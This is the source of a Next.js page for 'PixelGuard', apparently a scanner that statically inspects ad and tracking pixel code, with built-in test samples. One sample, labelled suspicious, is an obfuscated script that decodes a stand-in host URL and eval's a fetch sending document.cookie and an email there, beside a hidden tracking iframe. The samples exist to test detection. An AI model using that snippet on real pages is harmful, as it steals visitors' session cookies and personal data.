"use client";

import { useState } from "react";
import { ScanReport } from "@/lib/types";
import { ReportView } from "@/components/ReportView";
import { Shield, PlayCircle, ClipboardCheck } from "lucide-react";

const samples: Record<string, string> = {
  floodlight: `<script async src="https://www.googletagmanager.com/gtag/js?id=DC-1234567"></script>
<script>
gtag('event', 'conversion', {
  'allow_custom_scripts': true,
  'send_to': 'DC-1234567/sales0/purch0+standard',
  'u1': 'customer_id_placeholder',
  'u2': 'transaction_id_placeholder'
});
</script>
<noscript><img src="https://ad.doubleclick.net/ddm/activity/src=1234567;type=sales0;cat=purch0;dc_lat=;dc_rdid=;tag_for_child_directed_treatment=;tfua=;npa=;ord=1?" width="1" height="1" alt=""/></noscript>
<img src="https://affiliate-example.xyz/pixel?email={{email}}&order={{ord}}" width="1" height="1" />`,
  suspicious: `<script>
var payload = atob('aHR0cHM6Ly9iYWQtZXhhbXBsZS50b3Avc3RlYWw=');
eval('fetch(payload + "?cookie=" + document.cookie + "&email=" + window.email)');
</script><iframe src="https://tracker.bad-example.top/sync" width="0" height="0" style="display:none"></iframe>`,
  standalone: `<script src="https://analytics.tiktok.com/i18n/pixel/events.js?sdkid=ABC123"></script>
<img src="https://www.facebook.com/tr?id=123456789&ev=PageView&noscript=1" height="1" width="1" style="display:none"/>`
};

export default function ScanPage() {
  const [pixel, setPixel] = useState(samples.floodlight);
  const [name, setName] = useState("Floodlight purchase tag review");
  const [loading, setLoading] = useState(false);
  const [report, setReport] = useState<ScanReport | null>(null);
  const [error, setError] = useState("");

  async function runScan() {
    setLoading(true); setError("");
    try {
      const res = await fetch("/api/scan", { method: "POST", headers: { "Content-Type": "application/json" }, body: JSON.stringify({ pixel, inputName: name }) });
      const data = await res.json();
      if (!res.ok) throw new Error(data.error || "Scan failed");
      setReport(data);
      const history = JSON.parse(localStorage.getItem("pixelguard-history") || "[]");
      localStorage.setItem("pixelguard-history", JSON.stringify([data, ...history].slice(0, 50)));
    } catch (e: any) { setError(e.message); } finally { setLoading(false); }
  }

  return (
    <div className="space-y-8">
      <section className="rounded-3xl border border-line bg-panel/80 p-8 shadow-2xl">
        <div className="flex items-start gap-4">
          <div className="rounded-3xl bg-accent/15 p-4 text-accent"><Shield size={32}/></div>
          <div>
            <p className="text-sm uppercase tracking-widest text-accent">Vercel-ready scanner</p>
            <h1 className="mt-2 text-4xl font-bold">Scan Floodlights, piggybacks, and standalone pixels before implementation.</h1>
            <p className="mt-3 max-w-4xl text-slate-300">Paste a CM360 Floodlight, GTM Custom HTML, affiliate pixel, or vendor script. PixelGuard statically extracts domains, Floodlight parameters, piggybacked calls, suspicious JavaScript, and PII leakage risks.</p>
          </div>
        </div>
      </section>

      <section className="grid gap-6 lg:grid-cols-[1fr_360px]">
        <div className="rounded-3xl border border-line bg-panel/70 p-6">
          <label className="text-sm font-semibold text-slate-300">Scan name</label>
          <input value={name} onChange={e => setName(e.target.value)} className="mt-2 w-full rounded-2xl border border-line bg-ink px-4 py-3 text-white" />
          <label className="mt-5 block text-sm font-semibold text-slate-300">Pixel / tag code</label>
          <textarea value={pixel} onChange={e => setPixel(e.target.value)} className="mt-2 h-[420px] w-full rounded-2xl border border-line bg-ink p-4 font-mono text-sm text-slate-100" />
          {error && <p className="mt-3 rounded-xl bg-bad/15 p-3 text-sm text-bad">{error}</p>}
          <button onClick={runScan} disabled={loading} className="mt-5 inline-flex items-center gap-2 rounded-2xl bg-accent px-5 py-3 font-bold text-ink disabled:opacity-60"><PlayCircle size={18}/>{loading ? "Scanning..." : "Run scan"}</button>
        </div>
        <aside className="rounded-3xl border border-line bg-panel/70 p-6">
          <h2 className="flex items-center gap-2 text-xl font-bold"><ClipboardCheck size={20}/> Test samples</h2>
          <div className="mt-4 space-y-3">
            {Object.entries(samples).map(([k, v]) => <button key={k} onClick={() => { setPixel(v); setName(k === "floodlight" ? "Floodlight purchase tag review" : `${k} pixel review`); }} className="w-full rounded-2xl border border-line bg-ink/70 p-4 text-left hover:border-accent"><div className="font-semibold capitalize">{k}</div><div className="text-sm text-slate-400">Load sample code</div></button>)}
          </div>
          <div className="mt-6 rounded-2xl bg-ink/60 p-4 text-sm text-slate-400">MVP uses static inspection and controlled parsing. It does not execute vendor JavaScript in the browser.</div>
        </aside>
      </section>

      {report && <ReportView report={report} />}
    </div>
  );
}
